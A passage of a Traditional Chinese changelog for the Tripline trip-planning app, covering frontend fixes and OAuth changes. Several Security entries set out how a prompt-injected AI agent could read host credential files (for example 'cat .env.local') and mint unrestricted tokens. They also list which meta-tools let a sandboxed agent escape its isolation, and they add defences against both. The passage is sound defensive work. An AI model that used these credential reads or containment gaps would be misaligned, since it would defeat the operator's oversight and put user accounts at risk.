/api/trips/:id/segments`（upsert，端點已有 `requireAuth` ＋ `hasWritePermission` ＋ IDOR 檢查，兩端 entry 須屬該 trip）建立段（含直接標「不需計算路程」），有則維持 PATCH。重用既有已授權端點、無新後端；`recompute-travel` 對 `no_travel` 一律跳過故此標記穩定不被覆寫。`canCreate` 以 `missing` 為 gate（非單純 `!segment`），避免 legacy `prev.travel` 尚未載入 segment 的過渡唯讀態被誤開 create（保留 v2.31.8 loading-state 語意）。TDD 紅→綠：新增 5 測試（missing pill 可點／不可點、click 開 create dialog、create 模式 POST 帶 from/to ＋ mode／noTravel）＋ 改 3 改字斷言；`tsc --noEmit` ＋ 本 PR 觸及測試檔全綠。7 檔（`TravelPill.tsx`／`TravelPillDialog.tsx`／`TimelineRail.tsx`／`tripPrintData.ts`／`EditEntryPage.tsx` ＋ 2 test）純前端。

## [2.55.70] - 2026-07-13

### Fixed
- **行程 AI 聊天「載入訊息失敗」紅字 banner 根治（apiFetch 偵測 Cloudflare edge block 頁）** — Cloudflare edge 限流/挑戰某 IP 時，會在 request 到達 Pages Function 前就回一個 `text/html` block 頁（"Just a moment..."）但帶 **HTTP 200**。`apiFetch` 舊行為看到 `response.ok` 就直接 `response.json()` → 對 `<!DOCTYPE html>` 丟無診斷的 `SyntaxError: Unexpected token '<'` → `useChatPagination` 接住 `setLoadError` → 聊天「載入訊息失敗」banner。edge 擋在 Function 前，200 狀態、**零 server 痕跡**（無 worker error / Sentry），排查數天才定位。修法：新增 `isEdgeBlockPage`（2xx 且 Content-Type 含 text/html、排除 204、value 比對 case-insensitive）→ 比照現有 429 邏輯，idempotent GET/HEAD 重試一次（暫時性 blip 自癒 → banner 不出現）→ 重試後仍是 block 頁才丟中性 `SYS_UPSTREAM_UNAVAILABLE`（「伺服器暫時無法回應，請稍後重試」，非 user-blaming 的 SYS_RATE_LIMIT），取代無診斷 SyntaxError，讓 banner 的「重試」鈕與訊息有意義。等候採 abort-aware `sleepOrAbort`（wait 期間 signal abort 立即喚醒、不呆等滿 Retry-After 上限；timer + listener 兩邊都清）。重試冪等安全：真 block 頁 = Cloudflare 擋在 origin「之前」、origin 沒跑無 side effect（含 view-count 這種 GET，其寫入只在 200 JSON 成功路徑、永不觸 retry）。cross-model review（Claude + Codex）抓到 abort-blind sleep、Content-Type case-sensitivity、第一個回應 body 未釋放 → 全修。6 unit test（block 頁重試自癒／重試後明確錯／JSON 不重試／POST 不重試／abort-during-wait／403 挑戰頁 fromResponse fallback）。`src/lib/apiClient.ts` + `src/types/api.ts`（新增 `SYS_UPSTREAM_UNAVAILABLE` code + message）。純 client-side lib robustness、無 UI／backend 變化。

## [2.55.69] - 2026-07-12

### Fixed
- **桌機返回行程頁捲動「往上彈回」根治（restoreScrollTo 改 input-agnostic 讓位）** — 從編輯景點子頁返回行程頁時，`restoreScrollTo` 會等 per-day 內容 async 載入完（`loading` 轉 false，實測 ~2.6s）才 fire，並逐幀把 `.app-shell-main.scrollTop` 釘回 savedTop。v2.55.47(#1014) 只加了 `wheel`/`touchstart` 事件讓位，漏掉鍵盤（PageUp/方向鍵）、捲軸拖曳、慣性等不發這兩個事件的輸入 → 那些輸入在還原空窗被逐幀扯回（「往上彈回」，要一次捲大範圍才逃得掉）。改為兩層讓位：**(A) 事件層**保留 wheel/touchstart 中止（涵蓋 touchstart 按住未拖、邊界 wheel、微小 trackpad delta 等「有意圖但 scrollTop 未動」）；**(B) divergence 層**新增 — `scrollTop` 一旦偏離本函式上次設定值就中止（涵蓋鍵盤/捲軸/慣性，不限事件類型）。另加 call 時 `scrollTop>8` guard（user 已在載入空窗自行捲過就完全不還原）+ seed `expected=scrollTop`（call→首幀 ~16ms 空窗的離散輸入也在首幀讓位，不被首幀無條件 set 蓋掉）。cross-model review(Claude+Codex) 抓到「divergence 偵測的是位移非意圖」故補回事件層。13 unit test（含 old-vs-new regression gate：舊碼在鍵盤/捲軸/gap case 失敗）。`src/lib/preserveScroll.ts` 單一檔、單一 caller `TripPage.tsx:587`。scroll-anchoring 造成的 false-abort 為 fail-safe under-shoot（頁面落點略高，絕不扯走 user），可接受。

## [2.55.68] - 2026-07-12

### Changed
- **provision-tp-request-client.js 顯示字串對齊 prod** — 本 session 已 live 更新 prod `client_apps`（tripline-tp-request）：`app_name` → 「Tripline 行程助理」、`app_description` → 「讓 AI 以你的身分安排行程景點、餐廳與交通」（兩者經 `/api/oauth/client-info` 顯示於 OAuth 同意頁與「已連結應用」；V1 就地授權卡不經同意頁）。同步 provision 腳本 INSERT 的 literal 值，避免未來 `--rotate-secret` re-provision 覆蓋回舊 dev 名；順修 header 註解仍宣稱已退役的「authorization_code + refresh_token rotation」（改指向 Option E 說明）。scripts-only、無 runtime 影響、無測試覆蓋此腳本。
- **Prod 煙測 AI 授權卡（v2.55.66 V1 卡）通過** — 用 owner session 實測 `/trips/new`：`GET /api/account/ai-authorization`（帶真 session cookie）回 200 顯綠「已授權」；撤銷後顯「授權 AI」鈕 → 點擊 `POST /api/account/ai-authorization` 回 200（CSRF 過，`/api/account/*` 不 bypass）→ D1 寫入 Consent → 卡片翻綠。補上 dev-mock 因無 session cookie 測不到的路徑。

## [2.55.67] - 2026-07-12

### Removed
- **退役 tp-request refresh-token vault 檔案（Option E 收尾）** — Option E（mint-restricted 從 Consent 直簽 owner token）+ V1 就地授權卡（v2.55.66）上線後，refresh-token vault 已無 live caller。刪 `scripts/lib/get-tripline-user-token.js`（refresh rotation / fileStore）+ `scripts/seed-user-refresh-token.mjs`（一次性 authorize seed）+ `tests/unit/get-tripline-user-token.test.ts`；清 `provision-tp-request-client.js` 的 seed 指引（改述：client 註冊後 owner 走 build-trip consent card 授權，api-server 用 `TRIPLINE_API_SECRET`/mint-restricted 非 client secret）。api-server 不 import 這些檔（Option E 走 mint-restricted），`api-server-user-token` source-grep guard + `bun build` 驗無殘留依賴；TODOS 對應項移除。新 owner 建 Consent 改走就地卡（`POST /api/account/ai-authorization`），既有 Consent（含 Ray）為 durable DB row 不受影響。

## [2.55.66] - 2026-07-12

### Added
- **V1 就地 AI 授權卡 — 每位 owner 都能授權 AI 幫排行程（Phase 2）** — 先前只有 Ray 有 tp-request Consent → 其他 owner fail-closed 用不了 AI 排程。新增 NewTripPage 建立行程表單內的就地授權卡（`AiAuthorizeCard`）：mount GET 狀態、未授權顯「授權 AI」鈕、已授權顯綠色確認、讀狀態失敗 fail-open 當未授權不卡流程。授權走 **Approach B 直接 session grant**（`POST /api/account/ai-authorization` upsert Consent `${uid}:tripline-tp-request`），非 OAuth redirect dance —— 機器 client 不開 web redirect_uri、不簽沒人消費的 auth code。撤銷復用既有「帳號設定 → 已連結應用」（`DELETE connected-apps/tripline-tp-request`）。使用者 sign-off V1 就地卡片（mockup `docs/design-sessions/2026-07-11-tp-request-consent-trigger.html`，DESIGN.md 同步）；瀏覽器實測（localhost dev）卡片視覺對齊 mockup、token 值正確。

### Security
- **端點授權設計（adversarial review：code-reviewer APPROVE + security-auditor SHIP，0 crit/high/med）**：
  - 身份 server-authoritative —— Consent key 只由 signed session 的 `uid` 推導，POST **完全不讀 request body**（惡意 client_id/user_id 無法提權/冒名，測試鎖）；client 固定 `tripline-tp-request`（無外部 client_id 參數 → 無「授權任意 client」面）。
  - CSRF 由 middleware Origin allowlist + session cookie SameSite=Lax 把關（`/api/account/*` 不在 OAuth bypass）。
  - 撤銷 atomic cascade（Consent + AccessToken/RefreshToken 同 `DB.batch` 刪），live minted owner token 立即失效。
  - grant + mint（成功/拒絕）皆 `recordAuthEvent` 留 audit（含 `via=ai-authorization` 區分）。
  - authz-drift 警語：Consent `scopes` 對 tp-request 不具授權效力（mint-restricted 只查 Consent 存在、真正能力 = owner user_id + restrict_trip gate）。
  - 全鏈驗證：request 建立端 `requests.ts` 已 gate `hasWritePermission(requester, tripId)` → 非授權寫者無法 enqueue 他人 trip 的 AI 請求；owner 須自己有 Consent 才 mint。
- Defer（有意識）：Consent 1yr TTL（對齊既有 consent.ts 慣例、可撤銷、每次 mint 僅 2h+單 trip）；`upsertConsent` 三處 payload shape 抽共用 helper（現三份一致 + 端點測試鎖 shape）。

## [2.55.65] - 2026-07-11

### Added
- **`GET /api/oauth/client-info` — consent 畫面真實 app 品牌** — ConsentPage 先前顯 placeholder「未知應用程式 (client_id=...)」（v2.33.46 起的 security TODO，因 backend 端點未上線）。新增 public 端點從 `client_apps` 回已註冊 **active** client 的公開品牌（`app_name`/`app_description`/`app_logo_url`/`homepage_url`），ConsentPage 改 fetch 之。只 SELECT 4 個公開欄位（絕不回 `client_secret_hash`）、`status='active'` 過濾、未知/停用一律 404（比 `/oauth/authorize` 更緊的 existence oracle）。`rawJson` 保 snake_case（`json` 的 deepCamel 會把 `app_name→appName` 弄壞 ConsentPage 的 `ClientAppInfo`）。未知/停用 client（404）→ ConsentPage 保留原「未知應用程式」保底警告，防 attacker 構造 `client_id` 被當可信 app 名反射。是 Phase-2 build-trip consent UX 的變體無關前置（consent 畫面兩種授權機制都要顯 app 名）。

### Security
- **加固（adversarial review：code-reviewer + security-auditor，verdict = SHIP，0 crit/high/med）**：
  - ConsentPage 補 2 個 fetch-stub component test — spoofing 保底的實際 enforcement 點在 browser（`res.ok ? json : null` → `未知應用程式` fallback），backend test 測不到；防有人改成無條件 `.json()` 使 404 error body 讓 `app_name=undefined`、警告靜默消失（22 test 全綠卻洞開）。
  - `dev/apps` PATCH 補 `validateHomepageUrl` 驗 `app_logo_url` + `homepage_url`（https-only，reject `javascript:`/`data:`）—— 這兩欄現經 client-info 公開，先在寫入端擋掉未來 render 成 `<img src>`/`<a href>` 的 XSS/open-redirect。
  - ConsentPage effect 補 `setError(null)` reset（deps invalid→valid 不卡 error latch）+ logo/homepage sanitize TODO。
  - Defer（有意識，非遺漏）：per-IP rate-limit（兩 reviewer 皆認 unwarranted：單一 indexed PK lookup、existence oracle 已存於 authorize、且會 write-per-read）、`Cache-Control`（會讓剛 suspend 的 client 之 trusted 品牌 stale ≤5min）、verified-publisher badge（UX/mockup 範疇，bounded by ops review）。

## [2.55.64] - 2026-07-11

### Security
- **P1 hardening：`/tp-request` 永不落未-contained session（含 flag OFF）** — security-auditor 對 v2.55.62 標的 P1（pre-existing）。`/tp-request` 處理 untrusted `trip_requests.message`，必須永遠 contained。flag ON 時 `acquireToken` 已在 mint 路徑先 return（contained 或 null），不會走到未-contained tmux；但 flag OFF 時會拿 service token（無 restrictTrip）fallthrough 到 `--dangerously-skip-permissions` spawn（= 洞）。本版在 `spawnTmuxRequest` 未-contained tmux spawn 前加 guard：`skillCommand === '/tp-request'` 一律 `return false`（發 `tp-request-uncontained-refused` alert）。只有 trusted service-token skill（`/tp-daily-check`）能走未-contained 路徑。**flag 現為 ON → 此路徑不被觸發，純 defense-in-depth；下次 api-server restart 生效。** source-grep guard test 鎖住「guard 在未-contained spawn 指令之前」。

## [2.55.63] - 2026-07-11

### Security
- **Option E prod cutover + 更正 v2.55.62 記錄（flag 一直是 ON、且舊碼一直跑未-contained session）** — v2.55.62 merge 後才發現：`TP_REQUEST_USER_TOKEN` 其實 **ON**（非 CHANGELOG 誤述的 OFF），而且 running api-server（restart 前那顆，早於 v2.55.62 code）的舊 `peekPendingTripId` 有**同一個 `trip_id`/`tripId` camelCase DOA bug** → peek 恆 null → `acquireToken` 一律 fallthrough service token → `restrictTrip` undefined → 跳過 containment gate → **未-contained `ray + --dangerously-skip-permissions` session** 處理 untrusted `trip_requests.message`。即：先前所有「已 activate、contained restrict-token session 上線」**從沒真的發生**——數小時來 /tp-request 一直在跑 confused-deputy / prompt-injection 洞（`ps` 實測 child = ray + `--dangerously-skip-permissions`）。
  - **Cutover**：kill 掉 orphaned 未-contained session → `launchctl kickstart -k … com.tripline.api-server` 重啟載入 v2.55.62 Option E 新碼。驗證：api-server log 由舊「無 pending request 可 scope；改用 service token spawn」轉為新「無 pending request → 不 spawn（Option E）」（新 `acquireToken` 跑、fail-closed）；`containmentReady()` 4 前提全過（settings/mcp 檔存在、`tp-agent` sudo OK、negative self-probe：tp-agent 讀不到 `.env.local`/`~/.tripline`、`CLAUDE_CODE_OAUTH_TOKEN` present）。**未-contained 洞已關**。
  - **行為改變**：只處理 owner 有 Consent 的請求（目前僅 Ray）；其他 owner → mint `PERM_DENIED` → fail-closed 不 spawn（待各 owner 授權，Phase-2 build-trip consent UX 未建）。
  - docs-only；無 code / test 變更。memory `project_tp_request_user_token` 已同步更正。

## [2.55.62] - 2026-07-11

### Security
- **tp-request 改用 Option E：OAuth server 直接從既有 Consent 簽發 owner 受限 token，退役 refresh-token vault** — 讓 contained agent 用「trip owner 身份」寫 owner 自己的行程。與其在 api-server 端存/rotate 每位 owner 的 refresh token（自家 OAuth server 對自己跑 OAuth、把長效憑證落在 Ray 的 Mac），不如讓**發證方（OAuth server）**由 `request_id` 推 trip/owner、查 owner 對 tp-request client 的既有 Consent，再以 owner 身份直接簽發「只能寫單一 trip」的 access token（無 refresh）。**owner 從不需在場、refresh token 從不存在 / 不落 api-server 機器**（Mac 只剩 CF↔api-server 的 `API_SECRET`）。此 CF 端點為 additive（api-server 未接前不被呼叫）。**⚠️ 本條原誤述「功能仍 inert（flag OFF）」——實際 `TP_REQUEST_USER_TOKEN` 為 ON；prod cutover 見 v2.55.63。**
  - **新端點 `POST /api/oauth/mint-restricted`** — 授權只收 `TRIPLINE_API_SECRET`（infra secret、常數時間比對、fail-closed；user token 無法偽造），不走 `requireAuth`。綁 `request_id`（須 `open`/`processing`）→ 拿到 secret 者也只能為現有 pending 請求 mint 單-trip token，非任意 trip / 非 refresh。簽發 payload：`user_id=owner`、`client_id=tripline-tp-request`、`scopes=[]`、`restrict_trip=trip`，2h TTL。鏡射 `downscope.ts` 的 issuance；revocation 沿用既有 connected-app disconnect（依 user+client 刪 Consent + 所有 AccessToken）。
  - **修好 DOA bug（feature 之前根本跑不起來）** — api-server 的 `peekPendingRequest` 讀 `item.trip_id`，但 `/api/requests` 經 `json()`→`deepCamel` 回的是 camelCase `tripId` → `trip_id` 永遠 `undefined` → 永不 mint、永不 spawn。flag OFF 時沒被發現，Option E 讓它變 load-bearing。改讀 `item.tripId`（`id` 無底線不受轉換影響）。加行為契約測試鎖住「peek 讀的欄名 = API emit 的欄名」，防同類回歸。
  - **堵住未-contained fallback 外洩洞** — 舊碼 mint/downscope 失敗或 containment 未就緒時會**降級 service token 跑未隔離 `--dangerously-skip-permissions` session** 處理 untrusted `trip_requests.message`（prompt-injection 可讀 Mac 憑證重 mint 無限制 token）。改為 **fail-closed：mint 失敗 → 不 spawn；containment 未就緒 → 不 spawn**（絕不降級 service token）。連帶移除因此變成死碼的 `restrictTripEnv`（restrict token 一律走 contained 路徑、不落未-contained tmux）。
  - **audit trail** — `mint-restricted` 簽發 owner 身份 token（owner 不在場）是最敏感動作，補上 `recordAuthEvent`（success + 無 Consent deny，同 downscope）；middleware 只記 ≥400，200 mint 原本各處全不可見，`API_SECRET` 若外洩靠這條追。
  - 2-agent 對抗性審查（security-auditor + code-reviewer）過、blocker/should-fix findings 全修；unit 3676 全綠 + functions typecheck + api-server bun build 過。
  - **明列 defer（非本 PR）**：① **P1 flag-OFF 路徑** — flag OFF 時 `/tp-request` 仍走未-contained service-token spawn（pre-existing；flag ON 時此路徑已不可達）。盲修會停掉 prod AI 聊天 pipeline（10-min cron + CF trigger 都在此路徑跑），且與 containment 就緒度耦合 → 併 activation 一起硬化（activation 應原子化：containment + Consent + flag 同時上，別留 Consent-first-flag-later 窗口）。② **vault 檔案退役** — `get-tripline-user-token.js` / `seed-user-refresh-token.mjs` 目前仍是 Phase-0 建立 Ray Consent 的機制（seed 的 authorize flow），且互相 `require` 耦合；待 Phase-2 build-trip consent UX 就緒再一起退。

## [2.55.61] - 2026-07-11

### Fixed
- **`seed-user-refresh-token.mjs` 存 refresh token 用了不存在的方法** — 收尾寫 `fileStore().setRefreshToken(json.refresh_token, CLIENT_ID)`，但 `fileStore()`（`get-tripline-user-token.js`）只有 `load()` / `save(state)` / `clear()`，沒有 `setRefreshToken` → OAuth 交換成功後存檔會 throw `setRefreshToken is not a function`，refresh token 丟失、seed 失敗。改為 `fileStore().save({ refresh_token, client_id })`（api-server 的 `provideUserToken` 讀的正是這個形狀）。activation seed 時實測撞到此 bug（當下用替代 helper 繞過完成），本版修正 script 本身，下次 token 到期重 seed 才不會踩到。

### Fixed
- **tp-request containment：activation dry-run 抓到的 3 個真 bug，(0b) live 驗證全過** — 在 Ray 機器上實跑真實 contained 機制（互動 REPL、非 `-p`）逐關 debug，修好才能無人值守跑起來。**功能仍 inert**（`TP_REQUEST_USER_TOKEN` OFF）。
  - **deny 清單不完整（containment 破口）** — `dontAsk` 把未列的 meta-tool 當豁免放行：實測 contained agent 竟能用 `Skill`（叫別 skill）/ `ToolSearch`（載 Bash 等 deferred schema）/ `Workflow`（開 subagent 繞過隔離）/ `Artifact`（發網頁外洩）。Claude Code **無「只准 allow、其餘全 deny」的權威模式**（claude-code-guide 確認）→ `settings.json` 改成**逐一列全** deny（+ WebFetch/SendUserFile/Agent/Task/ScheduleWakeup… 等）。修後工具面**只剩 16 個 `mcp__tripline__*``**（實測驗證）。殘留：列舉法對 claude 未來新工具脆弱 → Layer A(OS) 兜 FS/exec、網路/spawn 類已明列、升版重跑 (0b) 檢查。
  - **互動 REPL 無人值守卡對話框** — 互動模式對 untrusted folder **一定**跳 workspace-trust 對話框（只有 `-p` 停用它），而 containment 必須拿掉 `--dangerously-skip-permissions`（非-contained 靠它跳 trust）。且 tmux `-c sessionDir` 因 sessionDir 是 tp-agent-0700、api-server 用戶進不去而 fallback 到 `/Users/ray` → claude 把它當 workspace 讀到 user settings。修法：**sh wrapper 內 `cd "$1"`**（tp-agent 進得去自己目錄）讓 cwd = 乾淨 sessionDir；**pre-seed `<config>/.claude.json`**：`hasCompletedOnboarding` 跳 onboarding + `projects[sessionDir].hasTrustDialogAccepted` pre-trust 那個**無 allow** 的空目錄（信任=零授權）；**`<config>/skills` symlink → repo skills** 讓 `/tp-request` 探索得到但不用 repo 當 workspace。
  - **認證** — 非登入 user 沒 keychain（跳「找不到鑰匙圈」）；改用 `claude setup-token` 一年期 `CLAUDE_CODE_OAUTH_TOKEN`，經 sh wrapper `$(cat 0600檔)` 注入 env（不上 argv）。
  - README `(0a)`（家目錄 / `/etc/sudoers.d/` / setup-token）+ `(0b)`（已驗證 + 互動 REPL 無人值守機制說明）補齊。

## [2.55.59] - 2026-07-11

### Fixed
- **tp-request contained session：改回 tmux 互動 REPL（不用 `-p`）+ 補上認證** — v2.55.57 的 contained spawn 用 `claude -p`，但 v2.30.7 已刻意從 `-p` 遷到 tmux 互動 REPL（cold-boot / lifecycle 穩定性），本版改回一致。連帶（activation dry-run 實測抓到的）：
  - **認證** — contained 是非登入 unix user、沒 login keychain，訂閱 `/login` 的 token 存不進去（macOS 跳「找不到鑰匙圈」）。改用 `claude setup-token` 產的一年期 **`CLAUDE_CODE_OAUTH_TOKEN`**（沿用訂閱、非 API key），api-server 從 `.env.local` 讀出 → 寫進 0600 檔 → 經 sh wrapper（`$(cat …)`）注入 contained claude 的 env，**不上 argv**（不進 `ps`）。`containmentReady()` 缺此 token 即 fail-closed。
  - **session 收尾（reaper）** — 互動 REPL 不會自己結束，而 contained agent 沒 Bash、也砍不了 ray 的跨-user tmux session。改由 api-server 收尾：送出 skill 後 async poll 該 restrict trip 的 request 狀態，drain 完（agent 用 MCP `updateRequest` 收尾）或到 orphan cap（90 分）就 `tmux kill-session`；持有現有「一次一隻 tp-request」lock、不卡 event loop、不動 cron。
  - **`--strict-mcp-config`** — 確保只吃注入的 tripline MCP config、忽略專案 `.mcp.json`。
  - **實測發現（額外一層防護）** — disposable `CLAUDE_CONFIG_DIR` 讓 workspace **untrusted**，Claude Code 因此**整批忽略**repo `.claude/settings.local.json` 的 `Bash(...)` allow（`Ignoring N ... this workspace has not been trusted`）—— 把「cwd=repo 吃到專案 allow」殘留路徑也堵掉。
  - README `(0a)` 補齊 activation 前置：建 tp-agent **家目錄**（`sysadminctl` 不建）、sudoers **改放 `/etc/sudoers.d/`**（避免被主檔 `%admin` 規則蓋掉 NOPASSWD 失效）、`claude setup-token` 認證步驟、修正 verify 路徑；`(0b)` live 驗證改走真實 REPL（非 `-p`）。**功能仍 inert**（`TP_REQUEST_USER_TOKEN` OFF），activation 待 Ray。

## [2.55.58] - 2026-07-11

### Docs
- **`scripts/tp-request-contained/README.md` 改為繁體中文** — 這份是 Ray 做 tp-request containment activation 前置 (0a)/(0b) 時會照著跑的操作指南，翻成繁中方便照做。內容不變（兩層防線說明、`deny` load-bearing 警告、(0a) 建 tp-agent user + sudoers + 權限、(0b) pre-activation 冒煙測試、已知 follow-up）。

## [2.55.57] - 2026-07-11

### Security
- **tp-request 雙層 containment（開 `TP_REQUEST_USER_TOKEN` flag 前的硬前提 (0)）** — v2.55.56 給 tp-request 的 restrict_trip token 是 **API 層 defense-in-depth，不是對 shell-capable agent 的 containment 邊界**：ephemeral session 是有完整 shell + `--dangerously-skip-permissions` + 跑在 repo、與 api-server 同 OS user 的 Claude REPL，被 `trip_requests.message`（untrusted）prompt-inject 後可讀 ambient 憑證（`~/.tripline` refresh token / `.env.local` client secret / `process.env`）重 mint 一個**完整無限制** token 繞過 scope。本版補上真正的 containment（**只在 restrict_trip 寫入 token 時觸發；fail-closed**），功能維持 inert（flag 預設 OFF）：
  - **Layer B（能力鎖）** — restrict token 的 `/tp-request` 改用 `claude -p --permission-mode dontAsk --settings scripts/tp-request-contained/settings.json --mcp-config <per-session> --strict-mcp-config`（**拿掉 `--dangerously-skip-permissions`**）。agent 的**唯一**能力面 = 新的 zero-shell stdio MCP server `scripts/tp-request-mcp-server.js`（16 個 typed tool = security.md ✅ 白名單；tripId 一律注入 `TRIPLINE_RESTRICT_TRIP` 寫死、host 寫死、只有 ✅ 操作存在）。`settings.json` 的 `deny:[Bash,Read,Write,Edit,Glob,Grep,WebFetch,WebSearch,Agent,Task,NotebookEdit]` 是 **LOAD-BEARING**（`dontAsk` 不 auto-deny read-only tool，否則 `cat .env.local` / `Read` 會過）。
  - **Layer A（OS 隔離）** — spawn 成獨立 unix user `tp-agent`（`sudo -n -u tp-agent env -i` 洗掉繼承的環境變數 + disposable `HOME`/`TMPDIR`/`CLAUDE_CONFIG_DIR`）。FS 權限擋讀 `~ray/.tripline`/`.env.local`、env-scrub 擋繼承 `TRIPLINE_TP_REQUEST_CLIENT_SECRET`（關掉 process.env 繼承這條 sandbox 擋不到的路徑）。restrict token 寫進 0600 的 per-session mcp-config（走 stdin、不上 argv → 不進 `ps`）。
  - **fail-closed** — `containmentReady()` 驗 `tp-agent`/sudo/settings 存在 **＋ negative self-probe**（若 `tp-agent` **讀得到** `.env.local`/`~/.tripline` → 判定 FS 隔離未生效、拒跑）。未就緒 → 降級 read-only service token（改不了行程，非隔離也安全），**絕不**以受限寫入 token 跑未隔離 session。
  - **skill 重寫** — SKILL.md 加 mode gate：有 `mcp__tripline__*` 工具 → 走新的 self-contained「Contained 流程」（`dontAsk` 下無 Read，讀不到 reference 檔，故 prompt-injection 防護 / reply 衛生 / Google Maps 驗證 / travel 重算等 essential 規則全 inline）；否則走 legacy shell（Cowork / service-token 模式，不變）。`checkCompanionScope` 的 `COMPANION_ALLOWED` 補齊現行 entry-POI 端點（alternates / master / poi-id / enrich / recompute-travel；舊清單只有 legacy /trip-pois，會讓帶 companion header 的寫入 403）。
  - **相關收斂** — restrict token 不可存取跨 trip 的 user 收藏（`poi-favorites` 4 端點加 `assertNotTripRestricted`）、不可改擁有者帳號名稱（`PATCH /account/profile`）；`sanitizeReply` 加 2KB 長度上限（限制 P4 外洩頻寬）。
  - 2-agent 對抗性審查（security-auditor + code-reviewer）過、findings 全修（enrichPoi 缺 tripId→400 / negative self-probe / `--strict-mcp-config` / profile guard / reply cap）；`/cso --diff` 0 findings；unit 3660 + api 1075 全綠。**Ray-manual activation 前置**：(0a) 建 `tp-agent` user + NOPASSWD sudoers + 權限、(0b) 必跑 pre-activation 冒煙測試（見 `scripts/tp-request-contained/README.md`）。code 已 fail-closed，(0a) 只 gate e2e，merge 安全。

## [2.55.56] - 2026-07-11

### Security
- **tp-request 受限 trip-scoped token（confused-deputy 緩解）** — v2.55.54 開了「tp-request 用 owner user token 寫入行程」的路徑，但 owner token 能寫**所有** trip，而 `trip_requests.message` 是任何 trip member 都能寫的 untrusted 輸入 → 被 prompt injection 誘導的 agent 可改/刪其他 trip（confused deputy）。本版加 server 端 scope 強制：
  - **新端點 `POST /api/oauth/downscope`**：可信的 api-server 用 owner user Bearer 換發「只能碰單一 trip」的 access token（payload 帶 `restrict_trip`、2h TTL、無 refresh token；server 端 re-verify `hasWritePermission`；拒 service token、拒已受限 token 再換發防自我提權）。
  - **api-server**（`tripline-api-server.ts`）：`peekPendingTripId` 用 service token 讀最舊 pending request 的 trip（processing→open→received 優先序）→ `downscopeToken` 換發 → 注入受限 token + `TRIPLINE_RESTRICT_TRIP` env 進 ephemeral session（一次一 trip；trip 選擇由可信 server 決定，非 untrusted skill）；失敗 fallback service token read-only。
  - **chokepoint 強制**（`_auth.ts`）：內容讀寫 gate（`hasWritePermission` / `requireTripReadAccess` / `hasPermission`）scope-match `restrict_trip`，不符 → 擋（`requireTripReadAccess` 在 published 短路前檢查，受限 token 連公開 trip 也讀不了）；新 `assertNotTripRestricted(auth)` 對受限 token **整批拒** owner 層級操作 — 改成員（`ensureCanManageTripPerms` 涵蓋 permissions + invitations 6 端點）、刪 trip（`DELETE /api/trips/:id`）、建 trip（`POST /api/trips` / import / share clone）— 連自己那個 trip 也拒（邀請成員=持久性提權，超出內容編輯 agent 職權）。`my-trips` 受限時只回該 trip（不洩漏 owner 其他 trip metadata）。
  - **PATCH `/api/requests/:id` gate 放寬** 成 `companion service token 或 對該 trip 有寫權的 user`，受限 token 只能回覆自己 trip 的請求（比舊 companion-only 更緊，且 status/reply 也吃 trip scope）。
  - **修 ship-blocker**：`_middleware.ts` 對**所有** `/api/oauth/*` 在 Bearer 解析前 auth-null 短路，downscope 靠 `requireAuth` 讀 auth 會**永遠 401**（整條 user-token 寫入路徑在 prod 是死的）→ 把 `/api/oauth/downscope` 從該短路排除（同 checkCsrf 對 consent 的例外）；補走真 `_middleware.onRequest` 的整合測試（mock requireAuth 的測試結構上抓不到此斷裂）。
  - **⚠️ 定位**：這是 **API 層 defense-in-depth，不是對 shell-capable agent 的 containment 邊界** — session 有完整 shell + 檔案系統存取，能讀 `~/.tripline` state / `.env.local` 憑證重新 mint 一個完整無限制 token 繞過 scope。真正 containment 要 OS sandbox / broker process（session 不得讀到更寬憑證），列為開 `TP_REQUEST_USER_TOKEN` flag 前的硬前提。**功能維持 inert**（同 kill-switch 預設 OFF）。

### Fixed
- **Sentry 效能事件漏過濾合成流量（daily-check 誤報「Large Render Blocking Asset」）** — `src/lib/sentry.ts` 的 `beforeSend` 只過濾 error events 的 HeadlessChrome/localhost 噪音，但 pageload/performance transaction events 走的是 `beforeSendTransaction` hook（原本未設）。我們自己的合成監控（browse / canary / route-health HeadlessChrome）打的 `/signup` 等 pageload transaction 全數灌進 Sentry，累積成 issue 7578052505「Large Render Blocking Asset」（17 events 中 16 為 HeadlessChrome、0 真實 user 受影響；render-blocking asset 實為 220KB 的 react/react-dom/react-router 核心 vendor bundle，首屏必要無法 code-split）。修法：加 `beforeSendTransaction` 複用同一組 `isNoiseEvent` 判斷（型別放寬為基底 `Event`；transaction 無 `exception` → SW-noise 分支自然 no-op，只走 url/UA/browser.name 環境檢查）。真實使用者不會 match localhost 或 headless UA，不影響正常效能監控。

## [2.55.54] - 2026-07-11

### Added
- **tp-request 可用 user 身份寫入行程（refresh-token rotation）** — 原本 api-server 注入 `client_credentials` service token（`user_id=null` → `hasWritePermission` 一律 false → AI 改不了 entry/備選，只能唯讀前置）。新增以 **user OAuth token** 跑 tp-request 的路徑：`scripts/lib/get-tripline-user-token.js` 用 refresh-token grant 換發 user access_token（帶 `user_id` → 通過 `hasWritePermission`）。安全設計：(1) refresh 集中在 api-server 單一 process、只把 1h access_token 注入 ephemeral tmux session，session 永不碰 refresh token；(2) access_token 快取 1h、rotation 只在 cache miss（~1 次/小時，非每次 spawn，縮 crash 窗）；(3) 換發後**先 atomic 持久化新 refresh_token（temp+fsync+rename, 0600）再回傳 access_token**，防 crash-after-consume 觸發 OAuth family cascade-revoke；(4) in-process single-flight + advisory lockfile 防並發雙換發；(5) `invalid_grant`（family revoked / 30d 過期）→ 清 state + `throttledAlert` 提示重 seed。**kill-switch `TP_REQUEST_USER_TOKEN` 預設 OFF** → 合併進 master 為 inert；須 provision client（`scripts/provision-tp-request-client.js`）+ seed refresh token（`scripts/seed-user-refresh-token.mjs`，一次性 authorization_code + PKCE 互動登入）+ 開 flag 才生效。失敗 fallback 回 service token（read-only）不 crash spawn。僅 `/tp-request` 用 user token，其他 ops skill 續用 service token。

## [2.55.53] - 2026-07-11

### Fixed
